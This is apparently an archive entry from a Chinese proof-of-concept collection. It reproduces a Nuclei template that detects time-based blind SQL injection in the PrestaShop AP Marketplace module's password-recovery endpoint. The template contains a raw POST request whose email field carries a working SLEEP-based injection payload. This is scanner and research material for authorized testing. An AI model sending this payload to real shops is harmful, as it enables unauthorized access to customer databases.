---
title: 'prestashop-apmarketplace-sqli: PrestaShop Ap Marketplace - SQL Injection'
cve: ''
severity: 高危
type: ''
vendor: ''
product: PrestaShop Ap Marketplace
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/prestashop/prestashop-apmarketplace-sqli.yaml
biupoc_url: https://poc.biu.life/ti/xsi90bdduwdPJoGBl3Ccj4BSB37CjVFVdq6zL9iXFZy4BfPBm2KeW1VxBWWKrQAYjcF3xS5BGMgmsfcmBdGkR0JQ1arF5EI8XxfhOpB_ZsDPMmM
references:
- https://s4e.io/tools/prestashop-ap-marketplace-sql-injection
- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/prestashop/prestashop-apmarketplace-sqli.yaml
- https://github.com/SleepingBag945/dddd/blob/main/Update.md
- https://mygit.osfipin.com/release/120657487
- https://www.scribd.com/document/750003702/nykaa
---

# prestashop-apmarketplace-sqli: PrestaShop Ap Marketplace - SQL Injection

> 数据来源：[BiuPoC](https://poc.biu.life/ti/xsi90bdduwdPJoGBl3Ccj4BSB37CjVFVdq6zL9iXFZy4BfPBm2KeW1VxBWWKrQAYjcF3xS5BGMgmsfcmBdGkR0JQ1arF5EI8XxfhOpB_ZsDPMmM) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：PrestaShop Ap Marketplace
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

The AP Marketplace Prestashop module is vulnerable to Blind/Time SQL Injection. An attacker can exploit this vulnerability to execute arbitrary SQL queries on the underlying database.

## PoC

```yaml
id: prestashop-apmarketplace-sqli

info:
  name: PrestaShop Ap Marketplace - SQL Injection
  author: mastercho
  severity: high
  description: |
    The AP Marketplace Prestashop module is vulnerable to Blind/Time SQL Injection. An attacker can exploit this vulnerability to execute arbitrary SQL queries on the underlying database.
  reference:
    - https://www.openservis.cz/prestashop-blog/nejcastejsi-utoky-v-roce-2023-seznam-deravych-modulu-nemate-nejaky-z-nich-na-e-shopu-i-vy/#pll_switcher
  classification:
    cwe-id: CWE-89
  metadata:
    verified: true
    shodan-query: http.component:"Prestashop"
  tags: time-based-sqli,prestashop,sqli,vuln

http:
  - raw:
      - |
        @timeout: 20s
        POST /m/apmarketplace/passwordrecovery HTTP/1.1
        Host: {{Hostname}}
        Content-Type: application/x-www-form-urlencoded
        Referer: {{RootURL}}
        X-Requested-With: XMLHttpRequest

        email="+AND+(SELECT+3472+FROM+(SELECT(SLEEP(6)))UTQK)--+IGIe&submit_reset_pwd=

    host-redirects: true
    max-redirects: 3
    matchers:
      - type: dsl
        dsl:
          - 'duration>=6'
          - 'contains(body, "module-apmarketplace-passwordrecovery")'
        condition: and
# digest: 4a0a0047304502203be229c0bdaab9a715716d8e67df653a23d9f324d90d049ed39e36da45697b47022100b2c3ed23208ba09f0998b86a02fbabece53ff819b1724555d4a79e83418cab8a:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_prestashop-apmarketplace-sqli-prestashop-ap-marketplace-sql-injection.yaml`](../../pocs/2025/2025_prestashop-apmarketplace-sqli-prestashop-ap-marketplace-sql-injection.yaml)


## 参考链接

- https://s4e.io/tools/prestashop-ap-marketplace-sql-injection
- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/prestashop/prestashop-apmarketplace-sqli.yaml
- https://github.com/SleepingBag945/dddd/blob/main/Update.md
- https://mygit.osfipin.com/release/120657487
- https://www.scribd.com/document/750003702/nykaa
